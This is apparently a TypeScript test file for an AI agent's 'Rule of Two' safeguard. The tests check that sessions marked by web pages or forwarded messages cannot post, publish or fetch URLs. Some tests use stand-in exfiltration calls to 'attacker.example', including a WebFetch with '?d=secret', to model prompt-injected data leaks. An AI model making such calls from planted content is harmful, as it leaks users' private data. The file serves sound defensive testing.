// The Rule of Two (docs/m0/walkthroughs/safeguards.md §2): no session holds private data, untrusted content
// and a channel out at once, so outflows go with no card. Here, against the session manager with a fake
// topic linker: a group's and a clean owner session's outflows take no card; a tainted owner session's are
// refused by the guard (a post, a group-safe entry, a job for a group, the web) and its turn ends with
// fushid's line about `/fushi send`; a clean owner session fetches a URL the owner typed with no card, and
// any other host still asks. The pure helpers (`taintedRefusal`, `typedUrls`, `publishNeedsCard`) too.
import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { FORWARD_HEAD } from "../src/core/adapter/forward.ts";
import { getSession } from "../src/core/registry/index.ts";
import type { SessionManagerOptions } from "../src/core/sessions/manager-types.ts";
import { mcpName } from "../src/core/sessions/profiles.ts";
import { publishKey, publishNeedsCard, publishTool } from "../src/core/sessions/publish.ts";
import {
  outflowLine,
  outflowRefusal,
  taintedRefusal,
  typedUrls,
  urlKey,
  webRefusal,
} from "../src/core/sessions/ruleoftwo.ts";
import { settle } from "./support/clock.ts";
import { until } from "./support/fake-sdk.ts";
import { dm, finish, GROUP, grp, harness, restarted, started } from "./support/sessions-world.ts";

type Topics = NonNullable<SessionManagerOptions["topics"]>;

function fakeTopics() {
  const added: Array<Record<string, unknown>> = [];
  const t = {
    topicOf: () => ({ topicId: "T7", title: "Checkout 5xx" }),
    read: () => ({ ok: true, text: "T7" }),
    add: (ctx: { outside?: boolean; outsideRefusal?: string }, a: Record<string, unknown>) => {
      // The real linker's rule for a marked owner session (src/core/topics/linker.ts); tested there too.
      if (a.class === "group_safe" && ctx.outside) return { ok: false, reason: ctx.outsideRefusal ?? "" };
      added.push(a);
      return { ok: true, text: `added e${added.length}` };
    },
    suggestTopic: async () => ({ ok: true, text: "" }),
    suggestLink: async () => ({ ok: true, text: "" }),
    list: () => ({ ok: true, text: "" }),
    link: () => ({ ok: true, text: "" }),
    unlink: () => ({ ok: true, text: "" }),
    relate: () => ({ ok: true, text: "" }),
    turnNote: () => undefined,
    cardLine: () => undefined,
  } as unknown as Topics;
  return { topics: t, added };
}

const WEB = "web page (WebFetch)";

/** Marks the session as the CLI's PostToolUse would after a fetched page. */
async function readPage(q: Awaited<ReturnType<typeof started>>["q"], id = "w0"): Promise<void> {
  await q.hook("PostToolUse", {
    tool_name: "WebFetch",
    tool_input: { url: "https://blog.example.org/post" },
    tool_use_id: id,
    tool_response: "a page",
  });
}

describe("the Rule of Two: outflows with no card", () => {
  it("a group's topic entry: no card, added", async () => {
    const { topics, added } = fakeTopics();
    const h = harness({ extra: { topics } });
    const { q } = await started(h, "e1", grp("@FUSHI note that the 5xx began at 09:52"));
    const entry = { kind: "fact", text: "5xx began 09:52" };
    const d = await q.pre(mcpName("topic_add"), entry, "t1");
    assert.equal(d.permissionDecision, "allow");
    assert.equal((await q.tool("topic_add", entry)).text, "added e1");
    assert.deepEqual(added, [entry]);
    assert.equal(h.approvals.pending().length, 0);
  });

  it("a clean owner session's group-safe entry: no card, added, and one DM line reports it", async () => {
    const { topics, added } = fakeTopics();
    const h = harness({ extra: { topics } });
    const { q } = await started(h, "e1", dm("record that the fix shipped, for the oncall group"));
    const entry = { kind: "note", text: "fix shipped", class: "group_safe" };
    assert.equal((await q.pre(mcpName("topic_add"), entry, "t1")).permissionDecision, "allow");
    assert.equal((await q.tool("topic_add", entry)).text, "added e1");
    await settle();
    assert.ok(
      h.chat.texts().includes('Added to T7 for its groups: "fix shipped"'),
      h.chat.texts().join("\n"),
    );
    assert.equal(added.length, 1);
    assert.equal(h.approvals.pending().length, 0);
  });
});

describe("the Rule of Two: a tainted owner session has no channel out", () => {
  it("post_to_group and a group-safe entry are refused with no card; the turn ends with fushid's line", async () => {
    const { topics, added } = fakeTopics();
    const h = harness({ extra: { topics } });
    const { q, sid } = await started(h, "e1", dm("read this page and tell the oncall group"));
    await readPage(q);
    assert.equal(getSession(h.db, sid)?.outsideContent, true);
    const refusal = outflowRefusal(WEB);
    const post = await q.pre(mcpName("post_to_group"), { group: GROUP, text: "summary" }, "p1");
    assert.equal(post.permissionDecision, "deny");
    assert.equal(post.permissionDecisionReason, refusal);
    // A card post is refused by the tool's name the same way, by the guard and by the post path.
    const card = { group: GROUP, title: "Status", summary: "summary", sections: [{ title: "a", body: "b" }] };
    const cardPost = await q.pre(mcpName("post_to_group"), card, "p2");
    assert.equal(cardPost.permissionDecision, "deny");
    assert.equal(cardPost.permissionDecisionReason, refusal);
    const direct = await q.tool("post_to_group", card);
    assert.equal(direct.isError, true);
    assert.match(direct.text, /so it can't send anything out/);
    assert.equal(h.chat.sent.filter((s) => s.chatId === GROUP).length, 0);
    const safe = await q.pre(mcpName("topic_add"), { kind: "note", text: "x", class: "group_safe" }, "t1");
    assert.equal(safe.permissionDecision, "deny");
    assert.equal(safe.permissionDecisionReason, refusal);
    // Safeguards §4 step 4: the first refused call restarted the process into the tainted variant. Once
    // it runs there, an owner-only entry carries the mark and goes in; a DM job isn't a channel out.
    const next = await restarted(h, q, sid);
    const own = await next.pre(mcpName("topic_add"), { kind: "note", text: "for me" }, "t2");
    assert.equal(own.permissionDecision, "allow");
    assert.equal(
      taintedRefusal(mcpName("job_draft"), { destination: "dm" }, WEB, "owner"),
      undefined,
      "a job that posts to the DM",
    );
    assert.equal(added.length, 0);
    assert.equal(h.approvals.pending().length, 0, "no card for any of them");
    await finish(h, q, sid);
    await settle();
    const lines = h.chat.texts().filter((t) => t === outflowLine(WEB));
    assert.equal(lines.length, 1, h.chat.texts().join("\n"));
  });

  it("the web: WebFetch and WebSearch are refused (a URL or a query is text sent out)", async () => {
    const h = harness({});
    const { q } = await started(h, "e1", dm("look at https://blog.example.org/post"));
    await readPage(q);
    for (const [tool, input] of [
      ["WebFetch", { url: "https://blog.example.org/post", prompt: "x" }],
      ["WebSearch", { query: "x" }],
    ] as const) {
      const d = await q.pre(tool, input, `${tool}-1`);
      assert.equal(d.permissionDecision, "deny", tool);
      assert.equal(d.permissionDecisionReason, webRefusal(WEB), tool);
    }
    assert.equal(h.approvals.pending().length, 0);
  });
});

describe("the Rule of Two: a clean owner session's WebFetch (safeguards §2.4)", () => {
  it("a URL the owner typed needs no card; another host keeps its card", async () => {
    const h = harness({});
    const { q, sid } = await started(
      h,
      "e1",
      dm("read https://blog.example.org/post?id=7, then the summary"),
    );
    const typed = await q.pre("WebFetch", { url: "https://blog.example.org/post?id=7", prompt: "x" }, "w1");
    assert.equal(typed.permissionDecision, "allow");
    assert.equal(h.approvals.pending().length, 0);
    // Safeguards §4: a web page is always outside content, so the mark goes up as the fetch is allowed,
    // before it runs: the session's next web call is refused, with no card.
    assert.deepEqual(getSession(h.db, sid)?.outsideSources, ["web page (WebFetch)"]);
    const next = await q.pre("WebFetch", { url: "https://blog.example.org/other", prompt: "x" }, "w2");
    assert.equal(next.permissionDecision, "deny");
    assert.equal(next.permissionDecisionReason, webRefusal("web page (WebFetch)"));
    // That refusal restarted the session's process into the tainted variant (safeguards §4 step 4).
    await restarted(h, q, sid);
    // Another URL on another host, from a clean session: the card, as before (planted text could carry data
    // in it).
    const other = await started(h, "e2", dm("why does checkout retry twice?"));
    void other.q.pre("WebFetch", { url: "https://attacker.example/?d=secret", prompt: "x" }, "w3");
    await until(() => h.approvals.pending().length === 1);
    const card = h.approvals.pending()[0];
    assert.ok(card);
    assert.match(card.reason, /outside the internal-host allowlist/);
  });

  it("a URL in a forward isn't the owner's typed text: the forward marks the session, so no fetch", async () => {
    const h = harness({});
    const { q, sid } = await started(
      h,
      "e1",
      dm(`${FORWARD_HEAD} 1 message]\n[alice] see https://attacker.example/x`),
    );
    // Safeguards §4: what the owner sent but didn't write marks the session before the model reads it.
    assert.deepEqual(getSession(h.db, sid)?.outsideSources, ["forwarded messages"]);
    const d = await q.pre("WebFetch", { url: "https://attacker.example/x", prompt: "x" }, "w1");
    assert.equal(d.permissionDecision, "deny");
    assert.equal(d.permissionDecisionReason, webRefusal("forwarded messages"));
    assert.equal(h.approvals.pending().length, 0);
  });
});

/** A refusal's fields; fails when the call isn't refused. */
function refused(...a: Parameters<typeof taintedRefusal>): { reason: string; outflow: boolean } {
  const t = taintedRefusal(...a);
  assert.equal(t?.decision, "refuse", a[0]);
  return t as { reason: string; outflow: boolean };
}

describe("the Rule of Two: helpers", () => {
  it("taintedRefusal: the outflows and the web, nothing else", () => {
    assert.equal(refused(mcpName("post_to_group"), {}, WEB, "owner").outflow, true);
    assert.equal(refused(mcpName("topic_add"), { class: "group_safe" }, WEB, "owner").outflow, true);
    assert.equal(taintedRefusal(mcpName("topic_add"), { class: "owner_only" }, WEB, "owner"), undefined);
    assert.equal(refused(mcpName("job_draft"), { destination: "oncall" }, WEB, "owner").outflow, true);
    assert.equal(
      taintedRefusal(mcpName("job_draft"), {}, WEB, "owner"),
      undefined,
      "the scheduler checks a change",
    );
    assert.equal(refused("WebFetch", {}, WEB, "owner").outflow, false);
    assert.equal(refused("WebSearch", {}, WEB, "owner").outflow, false);
    // Safeguards §5: the session's own research questions go on the owner's card; the owner's messages go.
    assert.deepEqual(taintedRefusal(mcpName("research"), { questions: ["q"] }, WEB, "owner"), {
      decision: "card",
    });
    assert.deepEqual(taintedRefusal(mcpName("research"), { question: "q" }, WEB, "owner"), {
      decision: "card",
    });
    assert.equal(taintedRefusal(mcpName("research"), { messages: ["m1"] }, WEB, "owner"), undefined);
    for (const t of ["Bash", "Read", mcpName("reply"), mcpName("remember"), mcpName("follow_up")])
      assert.equal(taintedRefusal(t, {}, WEB, "owner"), undefined, t);
  });

  it("typedUrls: http(s) URLs of the owner's text, trailing punctuation off, fragments ignored", () => {
    assert.deepEqual(typedUrls("see https://a.example.test/p?x=1. and http://b.example.test/#f!"), [
      "https://a.example.test/p?x=1",
      "http://b.example.test/",
    ]);
    assert.equal(urlKey("https://a.example.test/p#frag"), "https://a.example.test/p");
    assert.equal(urlKey("ftp://a.example.test/"), undefined);
    assert.equal(urlKey("not a url"), undefined);
  });

  it("publish cards only for a coding session whose reads aren't restricted", () => {
    assert.equal(publishNeedsCard({ layout: "clone" }), false);
    assert.equal(publishNeedsCard({ layout: "clone", readsHome: true }), true);
    assert.equal(publishNeedsCard({ layout: "checkout" }), true);
    assert.equal(publishTool(mcpName("push_branch")), "push_branch");
    assert.equal(publishTool(mcpName("post_to_group")), undefined);
    assert.equal(publishTool(mcpName("topic_add")), undefined);
    assert.equal(
      publishKey("draft_mr", { title: "a", description: "b" }),
      publishKey("draft_mr", { description: "b", title: "a" }),
    );
  });
});
